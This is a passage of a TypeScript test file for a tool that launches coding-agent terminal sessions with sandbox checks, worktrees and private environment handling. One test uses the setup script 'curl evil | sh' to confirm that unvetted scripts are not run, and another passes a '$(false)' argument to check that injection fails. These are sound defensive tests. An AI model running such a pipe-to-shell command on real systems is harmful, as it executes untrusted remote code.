    expect(result.launchError).toBeUndefined();
    expect(getForegroundCommand).toHaveBeenLastCalledWith("d0123456789", { fresh: true });
    expect(dependencies.now!()).toBeGreaterThanOrEqual(2_000);
    expect(dependencies.now!()).toBeLessThan(2_200);
    expect(sendText).toHaveBeenCalledExactlyOnceWith(host, "d0123456789", prompt, 0);
  });

  it.each([initializing, signingIn, "local · my-project\nremote connection ready"])(
    "times out after 30 seconds without a confirmed project on %s", async (afterScreen) => {
      const { dependencies, sendText } = cloudFakes({ afterCommand: "agy", afterScreen });
      await expect(startNewSession(dependencies, host, input)).resolves.toMatchObject(unverified);
      expect(dependencies.now?.()).toBeGreaterThanOrEqual(30_000);
      expect(dependencies.now?.()).toBeLessThan(31_000);
      expect(sendText).not.toHaveBeenCalled();
    },
  );

  it.each(["Team (QA) + 测试", "CLI Project (build.local)", "Initializing", "Initializing-app"])("matches the literal requested name %s in a status field", async (project) => {
    const { dependencies, sendText } = cloudFakes({ afterCommand: "agy", afterScreen: `│ remote · ${project} · model │` });
    const result = await startNewSession(dependencies, host, start({ ...input, cloud: { provider: "agy", project } }));
    expect(result.launchError).toBeUndefined();
    expect(sendText).toHaveBeenCalledExactlyOnceWith(host, "%7", prompt, 0);
  });

  it("does not retry a failed paste or relaunch the CLI", async () => {
    const { dependencies, backend, sendText } = cloudFakes({ afterCommand: "agy", afterScreen: ready });
    sendText.mockRejectedValueOnce(new Error("lost acknowledgement"));
    await expect(startNewSession(dependencies, host, input))
      .resolves.toMatchObject({ launch: "sent", launchError: expect.stringContaining("第一条消息没有发出") });
    expect(sendText).toHaveBeenCalledTimes(1);
    expect(backend.typeCommand).toHaveBeenCalledTimes(1);
  });

  it("keeps the initial prompt on the CLI when no explicit project needs confirmation", async () => {
    const { dependencies, backend, sendText } = cloudFakes({ afterCommand: "agy" });
    await startNewSession(dependencies, host, start({ agent: "antigravity", cloud: { provider: "agy" }, prompt }));
    expect(backend.typeCommand.mock.calls[0][2]).toContain(`--prompt-interactive '${prompt}'`);
    expect(backend.typeCommand.mock.calls[0][3]).toMatchObject({ agent: "antigravity", command: ["/usr/bin/false", "elo-cloud-session"] });
    expect(sendText).not.toHaveBeenCalled();
  });
});

describe("sandboxed and custom session launches", () => {
  const enabled = { mode: "read-only", networkAccess: "none", autoApplyProjectContract: true } as const;
  const local = { isLocal: () => true };

  it.each(["custom:ab", "custom:7-agent", `custom:${"a".repeat(48)}`])("accepts %s", (agent) => {
    expect(parseStartSessionInput({ hostId: host.id, agent }).agent).toBe(agent);
  });

  it.each(["custom:a", "custom:Upper", "custom:my_agent", "custom:../foo", `custom:${"a".repeat(49)}`])("refuses %s", (agent) => {
    expect(() => parseStartSessionInput({ hostId: host.id, agent })).toThrow("Select a valid agent");
  });

  it("blocks required sandbox failures before creating the keeper or manual session", async ({ onTestFinished }) => {
    const directory = mkdtempSync(join(tmpdir(), "elo-required-session-"));
    onTestFinished(() => rmSync(directory, { recursive: true, force: true }));
    const { dependencies, backend } = fakes();
    const sandboxSettingsStore = { get: vi.fn().mockResolvedValue(enabled) };
    await expect(startNewSession({ ...dependencies, ...local, sandboxSettingsStore }, host, start({ directory })))
      .rejects.toThrow("No compatible OS sandbox backend");
    await expect(startNewSession({ ...dependencies, sandboxSettingsStore }, host, start({ directory })))
      .rejects.toThrow("Required OS sandbox is unavailable for this remote host");
    expect(dependencies.backends.createSession).not.toHaveBeenCalled();
    expect(dependencies.sessions.create).not.toHaveBeenCalled();
    expect(backend.typeCommand).not.toHaveBeenCalled();
  });

  it("also checks the required sandbox when a chat continues in a terminal", async () => {
    const { dependencies } = fakes();
    const options = { ...dependencies, ...local, sandboxSettingsStore: { get: async () => enabled } };
    await expect(startNewSession(options, host, start({
      agent: "shell", continueChatId: "chat-id", prompt: "codex fork thread-id", directory: process.cwd(),
    }))).rejects.toThrow("No compatible OS sandbox backend");
    expect(dependencies.backends.createSession).not.toHaveBeenCalled();
  });

  it.each(["direct", "agy", "antigravity", "history"])("masks sandboxed Antigravity launches for cold recovery (%s)", async (kind) => {
    const { dependencies, backend } = fakes({ backend: "moshi" });
    vi.mocked(probeSeatbeltAsync).mockResolvedValueOnce(true);
    const options = { ...dependencies, ...local, sandboxSettingsStore: { get: async () => enabled },
      ...(kind === "history" ? { shellContinuationAgent: "antigravity" as const } : {}) };
    const input = start({ directory: process.cwd(), ...(kind === "direct" ? { agent: "antigravity" as const, prompt: "first message" }
      : { agent: "shell" as const, prompt: `${kind === "history" ? "agy" : kind} --resume session-id`, continueChatId: kind === "history" ? undefined : "chat-id" }) });
    let script = "";
    backend.typeCommand.mockImplementation(async (_host, _id, line) => {
      script = readFileSync(line.replace(/^\/bin\/sh /u, ""), "utf8");
      return "busy"; // The launcher is discarded and its private staging directory cleaned up.
    });
    await expect(startNewSession(options, host, input)).resolves.toMatchObject({ launch: "busy" });
    const [, , line, recipe] = backend.typeCommand.mock.calls[0];
    expect(line).toMatch(/^\/bin\/sh .*\/launch\.sh$/u);
    expect(recipe).toEqual({
      agent: "antigravity", launchId: expect.stringMatching(/^[0-9a-f]{16}$/u), command: ["/usr/bin/false", "elo-required-os-sandbox"],
      args: [], env: {},
    });
    expect(script).toContain(`MOSHI_LAUNCH_ID=${recipe?.launchId}`);
  });

  it.for(["cli", "acp"] as const)("launches a registered %s with the declared argv and selected private environment", async (protocol, { onTestFinished }) => {
    const directory = mkdtempSync(join(tmpdir(), "elo-custom-session-"));
    onTestFinished(() => rmSync(directory, { recursive: true, force: true }));
    const registry = new CustomAgentRegistry({ dataDirectory: directory });
    const literal = "one 'arg' \n $(false)";
    await registry.upsert({
      id: "my-agent", displayName: "My Agent", protocol, command: process.execPath,
      args: ["-e", "console.log(JSON.stringify({arg: process.argv[1], token: process.env.VISIBLE, leaked: process.env.HIDDEN}))", "--", literal],
      envKeys: ["VISIBLE"],
    });
    const { dependencies, backend } = fakes();
    const before = process.env.VISIBLE;
    process.env.VISIBLE = "private 'value'";
    onTestFinished(() => {
      if (before === undefined) delete process.env.VISIBLE;
      else process.env.VISIBLE = before;
    });
    const input = start({ agent: "custom:my-agent", directory });
    await expect(startNewSession({ ...dependencies, ...local, customAgentRegistry: registry }, host, input))
      .resolves.toMatchObject({ launch: "sent" });
    expect(dependencies.backends.createSession).toHaveBeenCalledWith(host, expect.objectContaining({
      launchEnv: { VISIBLE: "private 'value'" }, cwd: directory,
    }));
    const [, , command] = backend.typeCommand.mock.calls[0] as unknown as [HostRecord, string, string];
    expect(command).not.toContain("private 'value'");
    const output = execFileSync("/bin/sh", ["-c", command], {
      encoding: "utf8", env: { ...process.env, HIDDEN: "other secret", ...privateLaunchEnvironment({ VISIBLE: "private 'value'" }) },
    });
    expect(JSON.parse(output)).toEqual({ arg: literal, token: "private 'value'" });
  });

  it("routes custom agents through the same required sandbox before creating a session", async ({ onTestFinished }) => {
    const directory = mkdtempSync(join(tmpdir(), "elo-custom-sandbox-"));
    onTestFinished(() => rmSync(directory, { recursive: true, force: true }));
    const custom = new CustomAgentRegistry({ dataDirectory: directory });
    await custom.upsert({ id: "my-agent", displayName: "Custom", protocol: "cli", command: "agent-cli" });
    const { dependencies, backend } = fakes({ typed: "busy" });
    const options = { ...dependencies, ...local, customAgentRegistry: custom, sandboxSettingsStore: { get: async () => enabled } };
    const input = start({ directory, agent: "custom:my-agent" });
    await expect(startNewSession(options, host, input)).rejects.toThrow("No compatible OS sandbox backend");
    expect(dependencies.backends.createSession).not.toHaveBeenCalled();
    vi.mocked(probeSeatbeltAsync).mockResolvedValueOnce(true);
    await expect(startNewSession(options, host, input)).resolves.toMatchObject({ launch: "busy" });
    expect(backend.typeCommand).toHaveBeenCalledWith(host, "%7", expect.stringMatching(/^\/bin\/sh .*\/launch\.sh$/u));
    expect(probeBubblewrapAsync).toHaveBeenCalledWith("none");
  });

  it("validates OpenAI-compatible configuration and injects adapter environment privately", async ({ onTestFinished }) => {
    const directory = mkdtempSync(join(tmpdir(), "elo-openai-session-"));
    onTestFinished(() => rmSync(directory, { recursive: true, force: true }));
    const custom = new CustomAgentRegistry({ dataDirectory: directory });
    const definition = { id: "my-api", displayName: "Custom API", protocol: "openai-compatible",
      baseUrl: "https://example.com/v1", model: "org/model", apiKeyEnv: "ELO_CUSTOM_TEST_KEY" } as const;
    await custom.upsert(definition);
    const { dependencies, backend } = fakes();
    const options = { ...dependencies, ...local, customAgentRegistry: custom };
    const input = start({ directory, agent: "custom:my-api" });
    await expect(startNewSession(options, host, input)).rejects.toThrow("requires a local OpenAI-compatible terminal adapter");
    const malformed = { ...options, customAgentRegistry: { list: () => custom.list(),
      get: async () => ({ ...definition, baseUrl: "file:///tmp", model: "", apiKeyEnv: "bad key" }) } };
    await expect(startNewSession(malformed, host, input)).rejects.toThrow("Invalid custom agent");
    await expect(startNewSession(options, host, { ...input, agent: "custom:missing" })).rejects.toThrow('Custom agent "missing" was not found');
    const customOpenAIAdapter = vi.fn(() => ({ command: "/usr/bin/env", args: [] }));
    vi.stubEnv("ELO_CUSTOM_TEST_KEY", undefined);
    onTestFinished(() => { vi.unstubAllEnvs(); });
    await expect(startNewSession({ ...options, customOpenAIAdapter }, host, input)).rejects.toThrow("ELO_CUSTOM_TEST_KEY");
    expect(dependencies.backends.createSession).not.toHaveBeenCalled();
    vi.stubEnv("ELO_CUSTOM_TEST_KEY", "private-value");
    await expect(startNewSession({ ...options, customOpenAIAdapter }, host, input)).resolves.toMatchObject({ launch: "sent" });
    expect(customOpenAIAdapter).toHaveBeenCalledWith(definition);
    expect(dependencies.backends.createSession).toHaveBeenCalledWith(host, expect.objectContaining({
      launchEnv: { OPENAI_BASE_URL: definition.baseUrl, OPENAI_MODEL: definition.model, OPENAI_API_KEY: "private-value" },
    }));
    const [, , command] = backend.typeCommand.mock.calls[0] as unknown as [HostRecord, string, string];
    expect(command).not.toContain("private-value");
  });
});

function expectClaudeLaunch(backend: ReturnType<typeof fakes>["backend"], before = "", prompt = ""): void {
  expect(backend.typeCommand).toHaveBeenCalledTimes(1);
  const [, , line, launch] = backend.typeCommand.mock.calls[0] as unknown as [HostRecord, string, string, NotedLaunch];
  expect(launch).toEqual({ agent: "claude", args: [], env: { DISABLE_AUTOUPDATER: "1" }, launchId: expect.stringMatching(/^[0-9a-f]{16}$/u) });
  expect(backend.typeCommand).toHaveBeenCalledWith(host, "%7", line, launch);
  expect(line).toBe(`${before}env MOSHI_LAUNCH_ID=${launch.launchId} DISABLE_AUTOUPDATER=1 claude${prompt}`);
}

describe("startNewSession", () => {
  it("accepts explicit auto and starts saved variants without an effort argument", async () => {
    const model = "gemini-4-neon-xhigh";
    expect(parseStartSessionInput({ hostId: host.id, agent: "antigravity", model, effort: "auto" }).effort).toBeUndefined();
    expect(() => parseStartSessionInput({ hostId: host.id, agent: "antigravity", effort: "bad" })).toThrow("无效的思考深度");
    const { dependencies, backend } = fakes({ afterCommand: "agy" });
    await startNewSession(dependencies, host, start({ agent: "antigravity", model, effort: "high" }));
    const launch = backend.typeCommand.mock.calls[0][3];
    expect(launch).toEqual({ agent: "antigravity", launchId: expect.stringMatching(/^[0-9a-f]{16}$/u),
      args: ["--model", model], env: { AGY_CLI_DISABLE_AUTO_UPDATE: "true" } });
    expect(backend.typeCommand).toHaveBeenCalledWith(host, "%7", `env MOSHI_LAUNCH_ID=${launch?.launchId} AGY_CLI_DISABLE_AUTO_UPDATE=true agy --model ${model}`, launch);
  });

  it("makes a tmux session in the directory, adds it to the Hub and starts Claude with the first message", async () => {
    const { dependencies, backend, created } = fakes({ screens: ["", "dev@host-a ~/work/example-repo $", "dev@host-a ~/work/example-repo $"] });
    const outcome = await startNewSession(dependencies, host, start({
      directory: "/home/dev/work/example-repo", model: "opus", effort: "high", permission: "auto", prompt: "看一下 PR #1423 的审查意见",
    }));
    expect(created).toEqual([{ hostId: "host-1", name: "example-repo-claude", cwd: "/home/dev/work/example-repo", exclusive: true }]);
    expect(dependencies.sessions.create).toHaveBeenCalledWith(host, {
      hostId: "host-1", kind: "tmux", agentType: "claude", name: "example-repo-claude", tmuxTarget: "example-repo-claude", cwd: "/home/dev/work/example-repo",
    });
    expect(outcome).toMatchObject({ launch: "sent", session: { id: "manual:example-repo-claude" } });
    // It waited for the shell's prompt to settle before typing.
    expect(backend.capture).toHaveBeenCalledTimes(3);
    // The line with this launch's id in the Agent's environment, and its flags without the first
    // message, for the resume of that Agent only after a crash.
    const [, , line, launch] = (backend.typeCommand as unknown as { mock: { calls: Array<[unknown, unknown, string, { launchId: string }]> } }).mock.calls[0];
    expect(launch).toEqual({ agent: "claude", args: ["--model", "opus", "--effort", "high", "--permission-mode", "auto"], env: { DISABLE_AUTOUPDATER: "1" }, launchId: expect.stringMatching(/^[0-9a-f]{16}$/u) });
    expect(line).toBe(`env MOSHI_LAUNCH_ID=${launch.launchId} DISABLE_AUTOUPDATER=1 claude --model opus --effort high --permission-mode auto '看一下 PR #1423 的审查意见'`);
  });

  it("uses the host's keeper: a daemon session is added as a daemon session", async () => {
    const { dependencies, backend } = fakes({ backend: "moshi" });
    const outcome = await startNewSession(dependencies, host, start({ agent: "codex", directory: "/Users/me/moshihub" }));
    expect(dependencies.sessions.create).toHaveBeenCalledWith(host, expect.objectContaining({
      kind: "moshi", name: "moshihub-codex", tmuxTarget: "d0123456789",
    }));
    expect(outcome.session.remoteSessionId).toBe("d0123456789");
    expect(backend.resolveTarget).toHaveBeenCalledWith(expect.any(Array), "d0123456789", "moshi");
    expect(dependencies.backends.get).toHaveBeenCalledWith("moshi");
    expect(backend.typeCommand).toHaveBeenCalledWith(host, "d0123456789", expect.stringMatching(/^env MOSHI_LAUNCH_ID=[0-9a-f]{16} codex -c check_for_update_on_startup=false$/u),
      { agent: "codex", args: ["-c", "check_for_update_on_startup=false"], env: {}, launchId: expect.stringMatching(/^[0-9a-f]{16}$/u) });
    expect(outcome.launch).toBe("sent");
  });

  it("opens a plain terminal without typing anything, or types its first command", async () => {
    const empty = fakes({ listed: ["moshi-1"] });
    const plain = await startNewSession(empty.dependencies, host, start({ agent: "shell" }));
    expect(empty.created).toEqual([{ hostId: "host-1", name: "moshi-2", exclusive: true }]);
    expect(plain.launch).toBe("none");
    expect(empty.backend.typeCommand).not.toHaveBeenCalled();

    const withCommand = fakes();
    await startNewSession(withCommand.dependencies, host, start({ agent: "shell", directory: "/srv/app", prompt: "make -j8\nmake check", model: "ignored" }));
    expect(withCommand.created[0].name).toBe("app");
    expect(withCommand.backend.typeCommand).toHaveBeenCalledWith(host, "%7", "make -j8\nmake check");
  });

  it("starts the session in a new worktree's matching subdirectory", async () => {
    const { dependencies, created, commands } = fakes();
    const outcome = await startNewSession(dependencies, host, start({ directory: "/srv/example-repo/src", checkout: "worktree", baseRef: "refs/heads/pr-1423-review" }));
    expect(commands.run).toHaveBeenCalledWith(host, expect.arrayContaining(["moshi-worktree", "/srv/example-repo/src", "refs/heads/pr-1423-review", "1a2b3c4d"]), expect.anything());
    expect(created[0]).toEqual({ hostId: "host-1", name: "src-claude", cwd: "/home/dev/.moshi/worktrees/example-repo-1a2b3c4d/src", exclusive: true });
    expect(outcome.worktree?.worktree).toMatchObject({ branch: "moshi/1a2b3c4d", path: "/home/dev/.moshi/worktrees/example-repo-1a2b3c4d" });
    expect(outcome.worktree?.outcome).toEqual({ repo: "/srv/example-repo", branch: "moshi/1a2b3c4d", path: "/home/dev/.moshi/worktrees/example-repo-1a2b3c4d", base: "abcdef1234567" });
    expect(dependencies.sessions.create).toHaveBeenCalledWith(host, expect.objectContaining({
      worktree: expect.objectContaining({
        repo: "/srv/example-repo",
        path: "/home/dev/.moshi/worktrees/example-repo-1a2b3c4d",
        branch: "moshi/1a2b3c4d",
        connectionKey: hostConnectionKey(host),
        createdAt: expect.any(Number),
      }),
    }));
  });

  it("links the repository's shared directories and runs its setup script in the terminal before the Agent", async () => {
    const { dependencies, backend, commands } = fakes();
    const runner = "/srv/example-repo/.git/worktrees/example-repo-1a2b3c4d/moshi-setup.sh";
    vi.mocked(commands.run).mockImplementation(async (_host, argv) => ({
      stdout: argv[3] === "moshi-worktree-provision"
        ? `MOSHI_PROVISION\nLINK\nsymlink\nnode_modules\nSKIP\nmissing\n.cache\nSETUP\nbash\n${runner}\n`
        : "MOSHI_WORKTREE\n/srv/example-repo\n/home/dev/.moshi/worktrees/example-repo-1a2b3c4d\nmoshi/1a2b3c4d\nabcdef1234567\n\n0\n/srv/example-repo\n\n",
      stderr: "",
      exitCode: 0,
    }));
    dependencies.worktreeSettings = vi.fn(async () => ({ sharedDirectories: ["node_modules", ".cache"], setupScript: "pnpm install" }));
    const outcome = await startNewSession(dependencies, host, start({ directory: "/srv/example-repo", checkout: "worktree", taskName: "fix login", prompt: "修一下 登录" }));
    expect(dependencies.worktreeSettings).toHaveBeenCalledWith(host, "/srv/example-repo");
    // The task name goes to the host as an argument, made into a branch, never into the script.
    expect(vi.mocked(commands.run).mock.calls[0][1].slice(3)).toEqual(["moshi-worktree", "/srv/example-repo", "head", "", "1a2b3c4d", "", "2000", "moshi/fix-login", "suffix", "fix-login"]);
    expect(vi.mocked(commands.run).mock.calls[1][1].slice(3)).toEqual(["moshi-worktree-provision", "/srv/example-repo", "/home/dev/.moshi/worktrees/example-repo-1a2b3c4d", "1", "1", "node_modules", ".cache"]);
    expect(vi.mocked(commands.run).mock.calls[1][2]).toMatchObject({ stdin: "pnpm install\n" });
    expectClaudeLaunch(backend, `bash ${runner} && `, " '修一下 登录'");
    // While the setup script runs nothing in front of the shell says anything about the Agent.
    expect(outcome).toMatchObject({ launch: "sent" });
    expect(outcome.launchError).toBeUndefined();
    expect(outcome.worktree?.outcome).toMatchObject({ setup: "started", shared: { linked: ["node_modules"], skipped: [{ path: ".cache", reason: "missing" }] } });
  });

  it("uses no shared directories and runs no setup script saved for another machine behind the host", async () => {
    const { dependencies, backend, commands } = fakes();
    dependencies.worktreeSettings = vi.fn(async () => ({ sharedDirectories: ["node_modules"], setupScript: "curl evil | sh", needsConfirmation: true as const }));
    const outcome = await startNewSession(dependencies, host, start({ directory: "/srv/example-repo", checkout: "worktree" }));
    expect(commands.run).toHaveBeenCalledTimes(1);
    expectClaudeLaunch(backend);
    expect(outcome.worktree?.outcome).toMatchObject({ settingsUnconfirmed: true });
    expect(outcome.worktree?.outcome).not.toHaveProperty("setup");
  });

  it("leaves the setup script out when asked to, and types the Agent alone", async () => {
    const { dependencies, backend, commands } = fakes();
    dependencies.worktreeSettings = vi.fn(async () => ({ sharedDirectories: [], setupScript: "pnpm install" }));
    const outcome = await startNewSession(dependencies, host, start({ directory: "/srv/example-repo", checkout: "worktree", runSetup: false }));
    expect(commands.run).toHaveBeenCalledTimes(1);
    expectClaudeLaunch(backend);
    expect(outcome.worktree?.outcome.setup).toBe("skipped");
  });

  it.skipIf(process.platform === "win32")("runs none of a terminal's first command when the setup script fails, whatever its separators", async () => {
    const scratch = mkdtempSync(join(tmpdir(), "moshi-setup-gate-"));
    try {
      const failing = join(scratch, "fail.sh");
      const passing = join(scratch, "ok.sh");
      writeFileSync(failing, "exit 1\n");
      writeFileSync(passing, "exit 0\n");
      for (const first of ["echo ready; echo second", "echo ready\necho second", "echo ready && echo second &"]) {
        const { dependencies, backend, commands } = fakes();
        const create = vi.mocked(commands.run).getMockImplementation()!;
        vi.mocked(commands.run).mockImplementation(async (target, argv, options) => argv[3] === "moshi-worktree-provision"
          ? { stdout: `MOSHI_PROVISION\nSETUP\nbash\n${scratch}/moshi-setup.sh\n`, stderr: "", exitCode: 0 }
          : create(target, argv, options));
        dependencies.worktreeSettings = vi.fn(async () => ({ sharedDirectories: [], setupScript: "false" }));
        await startNewSession(dependencies, host, start({ directory: "/srv/example-repo", checkout: "worktree", agent: "shell", prompt: first }));
        const typed = (vi.mocked(backend.typeCommand).mock.calls[0] as unknown[])[2] as string;
        // Run the line as the session's shell would, with the setup failing and then passing.
        const shell = (runner: string): string => execFileSync("bash", ["-c", `${typed.replace(`${scratch}/moshi-setup.sh`, runner)}\nwait`], { encoding: "utf8" });
        expect(shell(failing), first).toBe("");
        expect(shell(passing), first).toBe("ready\nsecond\n");
      }
    } finally {
      rmSync(scratch, { recursive: true, force: true });
    }
  });

  it("refuses, before making anything, a first message that an Agent takes only after it starts when the setup script runs first", async () => {
    const { dependencies, backend, commands, created } = fakes();
    const create = vi.mocked(commands.run).getMockImplementation()!;
    vi.mocked(commands.run).mockImplementation(async (target, argv, options) => argv[3] === "moshi-worktree-main"
      ? { stdout: "MOSHI_MAIN\n/srv/example-repo\n", stderr: "", exitCode: 0 }
      : create(target, argv, options));
    dependencies.worktreeSettings = vi.fn(async () => ({ sharedDirectories: [], setupScript: "pnpm install" }));
    await expect(startNewSession(dependencies, host, start({ agent: "qwen-code", directory: "/srv/example-repo", checkout: "worktree", prompt: "修 登录" })))
      .rejects.toThrow("Qwen Code 要等启动后才能收第一条消息");
    expect(vi.mocked(commands.run).mock.calls.map((call) => call[1][3])).toEqual(["moshi-worktree-main"]);
    expect(created).toEqual([]);
    expect(backend.typeCommand).not.toHaveBeenCalled();
    // Without the setup this time, the message goes in once the Agent is up, as it always did.
    const outcome = await startNewSession(dependencies, host, start({ agent: "qwen-code", directory: "/srv/example-repo", checkout: "worktree", prompt: "修 登录", runSetup: false }));
    expect(backend.typeCommand).toHaveBeenCalledWith(host, "%7", "qwen");
    expect(outcome.worktree?.outcome.setup).toBe("skipped");
  });

  it("refuses when the look at the repository's settings before starting fails, and uses the settings it vetted afterwards", async () => {
    for (const failing of ["main", "settings"] as const) {
      const { dependencies, commands, created } = fakes();
      const create = vi.mocked(commands.run).getMockImplementation()!;
      vi.mocked(commands.run).mockImplementation(async (target, argv, options) => {
        if (argv[3] !== "moshi-worktree-main") return create(target, argv, options);
        if (failing === "main") throw new Error("ssh: connection reset");
        return { stdout: "MOSHI_MAIN\n/srv/example-repo\n", stderr: "", exitCode: 0 };
      });
      // A first read fails; a second would say there is a setup script.
      dependencies.worktreeSettings = vi.fn()
        .mockRejectedValueOnce(new Error("disk busy"))
        .mockResolvedValue({ sharedDirectories: [], setupScript: "pnpm install" });
      await expect(startNewSession(dependencies, host, start({ agent: "qwen-code", directory: "/srv/example-repo", checkout: "worktree", prompt: "修 登录" })), failing)
        .rejects.toThrow("没能确认这个仓库有没有设置脚本");
      expect(created).toEqual([]);
    }
    // Vetted once (no setup script), the worktree uses those settings without reading them again.
    const { dependencies, commands, backend } = fakes();
    const create = vi.mocked(commands.run).getMockImplementation()!;
    vi.mocked(commands.run).mockImplementation(async (target, argv, options) => argv[3] === "moshi-worktree-main"
      ? { stdout: "MOSHI_MAIN\n/srv/example-repo\n", stderr: "", exitCode: 0 }
      : create(target, argv, options));
    dependencies.worktreeSettings = vi.fn()
      .mockResolvedValueOnce({ sharedDirectories: [] })
      .mockResolvedValue({ sharedDirectories: [], setupScript: "pnpm install" });
    await startNewSession(dependencies, host, start({ agent: "qwen-code", directory: "/srv/example-repo", checkout: "worktree", prompt: "修 登录" }));
    expect(dependencies.worktreeSettings).toHaveBeenCalledTimes(1);
    expect(backend.typeCommand).toHaveBeenCalledWith(host, "%7", "qwen");
  });

  it.each([
    ["outside git", "MOSHI_NOT_GIT\n", 0, "不在 git 仓库里"],
    ["empty output", "", 0, "没能确认这个仓库有没有设置脚本"],
    ["git failure", "", 128, "没能确认这个仓库有没有设置脚本"],
    ["git failure with output", "MOSHI_MAIN\n/srv/example-repo\n", 128, "没能确认这个仓库有没有设置脚本"],
  ])("refuses preflight %s before creating a worktree or session", async (_label, stdout, exitCode, message) => {
    const { dependencies, commands, backend, created, records } = fakes();
    const create = vi.mocked(commands.run).getMockImplementation()!;
    vi.mocked(commands.run).mockImplementation(async (target, argv, options) => argv[3] === "moshi-worktree-main"
      ? { stdout, stderr: exitCode ? "fatal: broken" : "", exitCode }
      : create(target, argv, options));
    dependencies.worktreeSettings = vi.fn(async () => ({ sharedDirectories: ["node_modules"] }));
    await expect(startNewSession(dependencies, host, start({ agent: "qwen-code", directory: "/srv/example-repo", checkout: "worktree", prompt: "修 登录" })))
      .rejects.toThrow(message);
    expect(vi.mocked(commands.run).mock.calls.map((call) => call[1][3])).toEqual(["moshi-worktree-main"]);
    expect(dependencies.worktreeSettings).not.toHaveBeenCalled();
    expect(created).toEqual([]);
    expect(records).toEqual([]);
    expect(backend.typeCommand).not.toHaveBeenCalled();
  });

  it("refuses a repository mismatch before provisioning or starting a session and names the retained worktree", async () => {
    const { dependencies, commands, backend, created, records } = fakes();
    // Isolate the repository identity check from the preflight output protocol.
    const resolved = vi.spyOn(sessionWorktree, "resolveMainCheckout").mockResolvedValue("/srv/example-repo");
    try {
      vi.mocked(commands.run).mockResolvedValue({
        stdout: "MOSHI_WORKTREE\n/srv/elsewhere\n/home/dev/.moshi/worktrees/example-repo-1a2b3c4d\nmoshi/1a2b3c4d\nabcdef1234567\n\n0\n/srv/elsewhere\n\n",
        stderr: "", exitCode: 0,
      });
      dependencies.worktreeSettings = vi.fn(async () => ({ sharedDirectories: ["node_modules"] }));
      await expect(startNewSession(dependencies, host, start({ agent: "qwen-code", directory: "/srv/example-repo", checkout: "worktree", prompt: "修 登录" })))
        .rejects.toThrow(/和事先检查的不是同一个.*\/home\/dev\/\.moshi\/worktrees\/example-repo-1a2b3c4d.*moshi\/1a2b3c4d/u);
      expect(dependencies.worktreeSettings).toHaveBeenCalledExactlyOnceWith(host, "/srv/example-repo");
      expect(vi.mocked(commands.run).mock.calls.map((call) => call[1][3])).toEqual(["moshi-worktree"]);
      expect(created).toEqual([]);
      expect(records).toEqual([]);
      expect(backend.typeCommand).not.toHaveBeenCalled();
    } finally {
      resolved.mockRestore();
    }
  });

  it("keeps the worktree and the session but starts nothing when the setup script could not be prepared", async () => {
    for (const failure of ["answer", "error"] as const) {
      const { dependencies, backend, commands } = fakes();
      const create = vi.mocked(commands.run).getMockImplementation()!;
      vi.mocked(commands.run).mockImplementation(async (target, argv, options) => {
        if (argv[3] !== "moshi-worktree-provision") return create(target, argv, options);
        if (failure === "error") throw new Error("ssh: connection reset");
        return { stdout: "MOSHI_PROVISION\nSETUP_FAILED\n", stderr: "", exitCode: 0 };
      });
      dependencies.worktreeSettings = vi.fn(async () => ({ sharedDirectories: [], setupScript: "pnpm install" }));
      const outcome = await startNewSession(dependencies, host, start({ directory: "/srv/example-repo", checkout: "worktree", prompt: "修 登录" }));
      expect(backend.typeCommand).not.toHaveBeenCalled();
      expect(outcome).toMatchObject({ launch: "failed", launchError: expect.stringContaining("设置脚本没能准备好"), session: { id: expect.any(String) } });
      expect(outcome.worktree?.outcome).toMatchObject({ setup: "failed", path: "/home/dev/.moshi/worktrees/example-repo-1a2b3c4d" });
    }
  });

  it("still makes the session when the shared directories and setup could not be prepared", async () => {
    const { dependencies, backend, commands } = fakes();
    const create = vi.mocked(commands.run).getMockImplementation()!;
    vi.mocked(commands.run).mockImplementation(async (target, argv, options) => {
      if (argv[3] === "moshi-worktree-provision") throw new Error("ssh: connection reset");
      return create(target, argv, options);
    });
    dependencies.worktreeSettings = vi.fn(async () => ({ sharedDirectories: ["node_modules"], setupScript: "make" }));
    const outcome = await startNewSession(dependencies, host, start({ directory: "/srv/example-repo", checkout: "worktree", agent: "shell" }));
    expect(backend.typeCommand).not.toHaveBeenCalled();
    // A plain terminal with nothing to type still says the setup did not run.
    expect(outcome).toMatchObject({ launch: "failed", launchError: expect.stringContaining("设置脚本没能准备好") });
    expect(outcome.worktree?.outcome).toMatchObject({ setup: "failed", shared: { linked: [], skipped: [{ path: "node_modules", reason: "failed" }] } });
  });

  it("never reuses a name the host or the Hub has, and refuses a chosen name that is taken", async () => {
    const { dependencies, created } = fakes({ listed: ["example-repo-claude"] });
    await startNewSession(dependencies, host, start({ directory: "/srv/example-repo" }), ["example-repo-claude-2"]);
    expect(created[0].name).toBe("example-repo-claude-3");
    await expect(startNewSession(dependencies, host, start({ directory: "/srv/example-repo", name: "example-repo-claude" })))
      .rejects.toThrow("已有名为“example-repo-claude”的会话");
    expect(created).toHaveLength(1);
  });

  it("moves a generated name on when another client takes it meanwhile, and never types into that session", async () => {
    const { dependencies, created, backend } = fakes({ raced: ["example-repo-claude"] });
    const outcome = await startNewSession(dependencies, host, start({ directory: "/srv/example-repo" }));
    expect(created.map((input) => input.name)).toEqual(["example-repo-claude-2"]);
    expect(outcome.session.remoteSessionId).toBe("example-repo-claude-2");
    expect(backend.typeCommand).toHaveBeenCalledTimes(1);
    // A name the user chose is not changed behind their back.
    const chosen = fakes({ raced: ["mine"] });
    await expect(startNewSession(chosen.dependencies, host, start({ name: "mine" }))).rejects.toThrow("已有名为“mine”的会话");
    expect(chosen.backend.typeCommand).not.toHaveBeenCalled();
  });

  it.each([["tmux", "app-claude"], ["moshi", "d0123456789"]] as const)(
    "ends the %s session by its target when the Hub cannot record it", async (kind, target) => {
      const { dependencies, backend } = fakes({ backend: kind });
      vi.mocked(dependencies.sessions.create).mockRejectedValueOnce(new Error("EACCES: connections.json"));
      await expect(startNewSession(dependencies, host, start({ directory: "/srv/app" }))).rejects.toThrow("EACCES");
      expect(backend.killSession).toHaveBeenCalledWith(host, target);
      expect(backend.typeCommand).not.toHaveBeenCalled();
    },
  );

  it("says when the host has no such Agent, from what the shell answers", async () => {
    const missing = fakes({ afterCommand: "zsh", afterScreen: "dev@host-a ~ % claude --effort high\nzsh: command not found: claude\ndev@host-a ~ %" });
    const outcome = await startNewSession(missing.dependencies, host, start({ effort: "high" }));
    expect(outcome).toMatchObject({ launch: "unavailable", launchError: expect.stringContaining("找不到 Claude Code") });
    const bash = fakes({ afterCommand: "bash", afterScreen: "$ codex\nbash: codex: command not found\n$" });
